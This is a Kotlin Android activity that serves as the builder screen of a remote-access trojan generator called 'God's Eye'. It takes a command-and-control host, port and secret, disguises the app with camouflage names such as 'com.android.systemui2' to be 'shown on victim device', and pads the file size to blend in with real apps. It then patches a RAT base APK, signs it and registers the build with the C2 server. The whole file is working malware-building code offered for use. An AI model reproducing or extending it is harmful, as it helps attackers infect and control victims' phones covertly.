package com.godseye.generator

import android.app.Activity
import android.content.ContentValues
import android.content.Intent
import android.graphics.*
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.MediaStore
import android.provider.OpenableColumns
import android.text.InputFilter
import android.view.*
import android.widget.*
import java.io.*

class BuilderActivity : Activity() {

    companion object {
        private const val REQ_ICON   = 0xAA
        private const val MAX_TARGET_MB = 500
    }

    // ── UI refs ───────────────────────────────────────────────────────────
    private lateinit var etHost:       EditText
    private lateinit var etPort:       EditText
    private lateinit var etSecret:     EditText
    private lateinit var etLabel:      EditText
    private lateinit var etPkg:        EditText
    private lateinit var etVerName:    EditText
    private lateinit var etVerCode:    EditText
    private lateinit var spinScheme:   Spinner
    private lateinit var btnGen:       Button
    private lateinit var btnPickIcon:  Button
    private lateinit var tvLog:        TextView
    private lateinit var tvBotId:      TextView
    private lateinit var tvIconStatus: TextView
    private lateinit var ivIconPrev:   ImageView
    private lateinit var seekSize:     SeekBar
    private lateinit var tvSizeLabel:  TextView
    private lateinit var cbPad:        CheckBox

    private var generatedBotId = ""
    private var generatedGenId = ""
    private var pickedIconPng:  ByteArray? = null
    private var targetSizeMb:   Int        = 0

    // ── onCreate ──────────────────────────────────────────────────────────

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val scroll = ScrollView(this)
        val root   = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(28, 48, 28, 48)
            setBackgroundColor(0xFF0D0D0D.toInt())
        }
        scroll.addView(root)
        scroll.setBackgroundColor(0xFF0D0D0D.toInt())

        // ── helpers ───────────────────────────────────────────────────────
        fun lp(w: Int = ViewGroup.LayoutParams.MATCH_PARENT,
               h: Int = ViewGroup.LayoutParams.WRAP_CONTENT,
               topMargin: Int = 0): LinearLayout.LayoutParams =
            LinearLayout.LayoutParams(w, h).also { it.topMargin = topMargin }

        fun section(text: String): TextView = TextView(this).apply {
            this.text = "── $text"
            textSize  = 11f
            setTextColor(0xFF00FF88.toInt())
            layoutParams = lp(topMargin = 24)
        }

        fun label(text: String): TextView = TextView(this).apply {
            this.text = text
            textSize  = 12f
            setTextColor(0xFFCCCCCC.toInt())
            layoutParams = lp(topMargin = 10)
        }

        fun edit(hint: String, inputType: Int = android.text.InputType.TYPE_CLASS_TEXT,
                 default: String = ""): EditText =
            EditText(this).apply {
                this.hint      = hint
                this.inputType = inputType
                setText(default)
                setTextColor(0xFFFFFFFF.toInt())
                setHintTextColor(0xFF555555.toInt())
                setBackgroundColor(0xFF1A1A1A.toInt())
                setPadding(20, 14, 20, 14)
                layoutParams = lp(topMargin = 4)
            }

        // ── Title ──────────────────────────────────────────────────────────
        root.addView(TextView(this).apply {
            text = "⚡  GOD'S EYE  —  APK GENERATOR"
            textSize = 18f
            setTextColor(0xFF00CFFF.toInt())
            gravity = Gravity.CENTER
            layoutParams = lp(topMargin = 8)
        })
        root.addView(TextView(this).apply {
            text = "MADARA x-MD | INC."
            textSize = 10f
            setTextColor(0xFF444444.toInt())
            gravity = Gravity.CENTER
        })

        // ── C2 Section ────────────────────────────────────────────────────
        root.addView(section("C2 CONNECTION"))

        root.addView(label("Host / IP"))
        etHost = edit("192.168.1.1  or  yourdomain.xyz")
        root.addView(etHost)

        root.addView(label("Port"))
        etPort = edit("26720", android.text.InputType.TYPE_CLASS_NUMBER, "26720")
        root.addView(etPort)

        root.addView(label("Scheme"))
        spinScheme = Spinner(this).apply {
            adapter = ArrayAdapter(context,
                android.R.layout.simple_spinner_item, arrayOf("ws", "wss")).also {
                it.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item)
            }
            layoutParams = lp(topMargin = 4)
        }
        root.addView(spinScheme)

        root.addView(label("Shared Secret  (SHA-256'd into token)"))
        etSecret = edit("server-side secret key")
        root.addView(etSecret)

        // ── App Identity Section ───────────────────────────────────────────
        root.addView(section("APP IDENTITY"))

        root.addView(label("App Name  (shown on victim device)"))
        etLabel = edit(Identity.randomCamouflageLabel(), default = Identity.randomCamouflageLabel())
        root.addView(etLabel)

        root.addView(label("Package Name"))
        etPkg = edit("com.android.systemui2", default = Identity.randomCamouflagePackage())
        root.addView(etPkg)

        root.addView(label("Version Name  (shown in Settings)"))
        etVerName = edit("1.0", default = "1.0")
        root.addView(etVerName)

        root.addView(label("Version Code  (integer)"))
        etVerCode = edit("1", android.text.InputType.TYPE_CLASS_NUMBER, "1")
        root.addView(etVerCode)

        // ── Icon Section ──────────────────────────────────────────────────
        root.addView(section("APP ICON"))

        // Preview + pick button side-by-side
        val iconRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = lp(topMargin = 8)
        }

        ivIconPrev = ImageView(this).apply {
            setImageResource(android.R.drawable.sym_def_app_icon)
            setBackgroundColor(0xFF1A1A1A.toInt())
            layoutParams = LinearLayout.LayoutParams(120, 120).also { it.marginEnd = 16 }
            scaleType = ImageView.ScaleType.FIT_CENTER
        }
        iconRow.addView(ivIconPrev)

        val iconCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        tvIconStatus = TextView(this).apply {
            text = "No icon selected\n(will keep original)"
            textSize = 11f
            setTextColor(0xFF888888.toInt())
        }
        iconCol.addView(tvIconStatus)

        btnPickIcon = Button(this).apply {
            text = "📂  Pick PNG / JPG"
            setBackgroundColor(0xFF1E3A5F.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            layoutParams = lp(topMargin = 8)
            setOnClickListener { pickIcon() }
        }
        iconCol.addView(btnPickIcon)

        val btnClearIcon = Button(this).apply {
            text = "✕  Clear Icon"
            setBackgroundColor(0xFF2A1A1A.toInt())
            setTextColor(0xFFFF6666.toInt())
            layoutParams = lp(topMargin = 4)
            setOnClickListener {
                pickedIconPng = null
                ivIconPrev.setImageResource(android.R.drawable.sym_def_app_icon)
                tvIconStatus.text = "No icon selected\n(will keep original)"
            }
        }
        iconCol.addView(btnClearIcon)
        iconRow.addView(iconCol)
        root.addView(iconRow)

        // ── Size Padding Section ──────────────────────────────────────────
        root.addView(section("APK SIZE PADDING"))

        root.addView(TextView(this).apply {
            text = "Pad the APK to a specific size to blend in with real apps.\n" +
                   "Uses incompressible pseudo-random bytes stored as assets/pad.bin.\n" +
                   "0 MB = no padding."
            textSize = 11f
            setTextColor(0xFF888888.toInt())
            layoutParams = lp(topMargin = 6)
        })

        cbPad = CheckBox(this).apply {
            text = "Enable size padding"
            setTextColor(0xFFCCCCCC.toInt())
            isChecked = false
            layoutParams = lp(topMargin = 10)
        }
        root.addView(cbPad)

        tvSizeLabel = TextView(this).apply {
            text = "Target size: 0 MB  (no padding)"
            textSize = 12f
            setTextColor(0xFF00FF88.toInt())
            layoutParams = lp(topMargin = 6)
        }
        root.addView(tvSizeLabel)

        seekSize = SeekBar(this).apply {
            max = MAX_TARGET_MB    // 0–500 MB
            progress = 0
            layoutParams = lp(topMargin = 4)
            setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
                override fun onProgressChanged(sb: SeekBar?, p: Int, fromUser: Boolean) {
                    targetSizeMb = p
                    tvSizeLabel.text = if (p == 0)
                        "Target size: 0 MB  (no padding)"
                    else
                        "Target size: $p MB"
                }
                override fun onStartTrackingTouch(sb: SeekBar?) {}
                override fun onStopTrackingTouch(sb: SeekBar?) {}
            })
        }
        root.addView(seekSize)

        // Manual MB input next to seekbar
        val sizeRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = lp(topMargin = 4)
        }
        sizeRow.addView(TextView(this).apply {
            text = "Or type MB: "
            setTextColor(0xFFCCCCCC.toInt())
            textSize = 12f
        })
        val etSizeMb = EditText(this).apply {
            inputType = android.text.InputType.TYPE_CLASS_NUMBER
            hint = "0"
            setTextColor(0xFFFFFFFF.toInt())
            setHintTextColor(0xFF555555.toInt())
            setBackgroundColor(0xFF1A1A1A.toInt())
            setPadding(16, 8, 16, 8)
            filters = arrayOf(InputFilter.LengthFilter(4))
            layoutParams = LinearLayout.LayoutParams(200,
                ViewGroup.LayoutParams.WRAP_CONTENT)
        }
        sizeRow.addView(etSizeMb)
        sizeRow.addView(Button(this).apply {
            text = "Set"
            setBackgroundColor(0xFF1E3A5F.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            setOnClickListener {
                val mb = etSizeMb.text.toString().toIntOrNull()?.coerceIn(0, MAX_TARGET_MB) ?: 0
                seekSize.progress = mb
                targetSizeMb = mb
                tvSizeLabel.text = if (mb == 0) "Target size: 0 MB  (no padding)" else "Target size: $mb MB"
            }
        })
        root.addView(sizeRow)

        // ── Campaign IDs ──────────────────────────────────────────────────
        root.addView(section("CAMPAIGN IDs  (auto-generated)"))
        tvBotId = TextView(this).apply {
            textSize = 11f
            setTextColor(0xFF00FF88.toInt())
            layoutParams = lp(topMargin = 4)
        }
        refreshIds()
        root.addView(tvBotId)
        root.addView(Button(this).apply {
            text = "↻  Regenerate IDs"
            setBackgroundColor(0xFF1A1A1A.toInt())
            setTextColor(0xFF00FF88.toInt())
            layoutParams = lp(topMargin = 6)
            setOnClickListener { refreshIds() }
        })

        // ── Build button ──────────────────────────────────────────────────
        root.addView(View(this).apply { layoutParams = lp(h = 2, topMargin = 32)
            setBackgroundColor(0xFF222222.toInt()) })

        btnGen = Button(this).apply {
            text = "⚙  BUILD APK"
            textSize = 17f
            setBackgroundColor(0xFF1A237E.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            layoutParams = lp(topMargin = 16)
        }
        btnGen.setOnClickListener { onBuild() }
        root.addView(btnGen)

        // ── Log area ──────────────────────────────────────────────────────
        root.addView(section("BUILD LOG"))
        tvLog = TextView(this).apply {
            textSize = 11f
            setTextColor(0xFF00FF00.toInt())
            setBackgroundColor(0xFF0A0A0A.toInt())
            setPadding(16, 16, 16, 16)
            layoutParams = lp(h = 500, topMargin = 6)
        }
        root.addView(tvLog)

        setContentView(scroll)
    }

    // ── Icon picker ───────────────────────────────────────────────────────

    private fun pickIcon() {
        val intent = Intent(Intent.ACTION_GET_CONTENT).apply {
            type = "image/*"
            addCategory(Intent.CATEGORY_OPENABLE)
        }
        startActivityForResult(Intent.createChooser(intent, "Pick Icon"), REQ_ICON)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_ICON && resultCode == RESULT_OK) {
            val uri = data?.data ?: return
            processIcon(uri)
        }
    }

    private fun processIcon(uri: Uri) {
        try {
            // Read raw bytes
            val raw = contentResolver.openInputStream(uri)?.readBytes() ?: return

            // Get file name for display
            val name = contentResolver.query(uri, null, null, null, null)?.use { c ->
                val idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                c.moveToFirst()
                if (idx >= 0) c.getString(idx) else "icon"
            } ?: "icon"

            // Decode → scale to 192×192 (xxxhdpi) → re-encode as PNG
            val original = BitmapFactory.decodeByteArray(raw, 0, raw.size)
                ?: run { toast("Could not decode image"); return }

            val scaled = Bitmap.createScaledBitmap(original, 192, 192, true)
            val out    = ByteArrayOutputStream()
            scaled.compress(Bitmap.CompressFormat.PNG, 100, out)
            pickedIconPng = out.toByteArray()

            // Update UI
            ivIconPrev.setImageBitmap(scaled)
            tvIconStatus.text = "✔ $name\n${pickedIconPng!!.size / 1024} KB (192×192 PNG)"

        } catch (t: Throwable) {
            toast("Icon error: ${t.message}")
        }
    }

    // ── Helpers ───────────────────────────────────────────────────────────

    private fun refreshIds() {
        generatedBotId = Identity.newBotId()
        generatedGenId = Identity.newGenId()
        tvBotId.text = "bot_id: $generatedBotId     gen_id: $generatedGenId"
    }

    private fun log(msg: String) = runOnUiThread { tvLog.append("$msg\n") }
    private fun toast(msg: String) =
        Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()

    // ── Build pipeline ────────────────────────────────────────────────────

    private fun onBuild() {
        val host    = etHost.text.toString().trim()
        val portStr = etPort.text.toString().trim()
        val secret  = etSecret.text.toString().trim()
        val label   = etLabel.text.toString().trim()
        val pkg     = etPkg.text.toString().trim()
        val verName = etVerName.text.toString().trim().ifBlank { "1.0" }
        val verCode = etVerCode.text.toString().toIntOrNull() ?: 1
        val scheme  = spinScheme.selectedItem.toString()

        if (host.isBlank())                   { toast("Enter C2 host"); return }
        if (portStr.isBlank())                { toast("Enter C2 port"); return }
        if (secret.isBlank())                 { toast("Enter shared secret"); return }
        if (label.isBlank())                  { toast("Enter app name"); return }
        if (pkg.isBlank() || !pkg.contains('.')){ toast("Enter valid package name"); return }

        val port = portStr.toIntOrNull() ?: run { toast("Invalid port"); return }

        val paddingEnabled = cbPad.isChecked
        val targetBytes    = if (paddingEnabled && targetSizeMb > 0)
            targetSizeMb.toLong() * 1024L * 1024L else 0L

        btnGen.isEnabled = false
        tvLog.text = ""

        val spec = PatchSpec(
            c2Host          = host,
            c2Port          = port,
            scheme          = scheme,
            wsPath          = "/ws",
            botId           = generatedBotId,
            genId           = generatedGenId,
            tokenHash       = Identity.tokenHash(generatedBotId, generatedGenId, secret),
            pkgName         = pkg,
            appLabel        = label,
            iconPng         = pickedIconPng,
            targetSizeBytes = targetBytes,
            versionName     = verName,
            versionCode     = verCode
        )

        Thread { runPipeline(spec) }.start()
    }

    private fun runPipeline(spec: PatchSpec) {
        try {
            log("[1/4] Loading base.apk from assets…")
            val baseApk = try {
                assets.open("base.apk").readBytes()
            } catch (e: Exception) {
                log("[ERR] base.apk not found in assets!")
                log("      Run build_pipeline.sh to build rat-apk first, then")
                log("      copy app-release-unsigned.apk → generator/app/src/main/assets/base.apk")
                runOnUiThread { btnGen.isEnabled = true }
                return
            }
            log("      Loaded: ${baseApk.size / 1024} KB")

            if (spec.iconPng != null)
                log("      Icon: ${spec.iconPng.size / 1024} KB (will inject into all mipmap slots)")
            if (spec.targetSizeBytes > 0)
                log("      Padding target: ${spec.targetSizeBytes / 1024 / 1024} MB")

            log("[2/4] Patching config, manifest, strings, icon…")
            val patched = ApkPatcher.patch(baseApk, spec)
            log("      Patched: ${patched.size / 1024} KB")

            if (spec.targetSizeBytes > 0 && patched.size < spec.targetSizeBytes) {
                log("      ⚠ Padded to: ${patched.size / 1024 / 1024} MB  " +
                    "(actual may differ slightly from target)")
            }

            log("[3/4] Signing…")
            val signed = Signer.sign(this, patched)
            if (signed == null) {
                log("[ERR] Signing failed — check debug.keystore in generator assets")
                runOnUiThread { btnGen.isEnabled = true }
                return
            }
            log("      Signed: ${signed.size / 1024} KB  (${signed.size / 1024 / 1024} MB)")

            log("[4/4] Saving to Downloads…")
            val fileName = "godseye_${spec.botId}.apk"
            if (saveToDownloads(signed, fileName)) {
                log("")
                log("✅ ═══════════════════════════════════")
                // Register this generator with C2 so bots are accepted
                log("[C2] Registering gen_id with C2…")
                C2Register.register(
                    c2Host    = spec.c2Host,
                    c2Port    = spec.c2Port,
                    scheme    = spec.scheme,
                    genId     = spec.genId,
                    tokenHash = spec.tokenHash
                ) { ok, msg ->
                    log(if (ok) "[C2] ✔ Registered with C2 successfully"
                        else    "[C2] ⚠ C2 registration failed: $msg (bots still work if C2 already knows this gen_id)")
                }
                log("   APK : Downloads/$fileName")
                log("   Size: ${signed.size / 1024 / 1024} MB  (${signed.size / 1024} KB)")
                log("   bot : ${spec.botId}")
                log("   gen : ${spec.genId}")
                log("   tok : ${spec.tokenHash.take(16)}…")
                log("   pkg : ${spec.pkgName}")
                log("   ver : ${spec.versionName} (${spec.versionCode})")
                log("   c2  : ${spec.scheme}://${spec.c2Host}:${spec.c2Port}${spec.wsPath}")
                log("   icon: ${if (spec.iconPng != null) "custom" else "original"}")
                log("═════════════════════════════════════")
            } else {
                log("[ERR] Failed to save APK to Downloads")
            }

        } catch (t: Throwable) {
            log("[ERR] ${t.javaClass.simpleName}: ${t.message}")
            t.printStackTrace()
        } finally {
            runOnUiThread { btnGen.isEnabled = true }
        }
    }

    // ── Save to Downloads ─────────────────────────────────────────────────

    private fun saveToDownloads(data: ByteArray, fileName: String): Boolean {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val values = ContentValues().apply {
                    put(MediaStore.Downloads.DISPLAY_NAME, fileName)
                    put(MediaStore.Downloads.MIME_TYPE,
                        "application/vnd.android.package-archive")
                    put(MediaStore.Downloads.IS_PENDING, 1)
                }
                val uri = contentResolver.insert(
                    MediaStore.Downloads.EXTERNAL_CONTENT_URI, values) ?: return false
                contentResolver.openOutputStream(uri)?.use { it.write(data) }
                values.clear()
                values.put(MediaStore.Downloads.IS_PENDING, 0)
                contentResolver.update(uri, values, null, null)
                true
            } else {
                @Suppress("DEPRECATION")
                val dir = Environment.getExternalStoragePublicDirectory(
                    Environment.DIRECTORY_DOWNLOADS)
                dir.mkdirs()
                FileOutputStream(File(dir, fileName)).use { it.write(data) }
                true
            }
        } catch (_: Throwable) { false }
    }
}
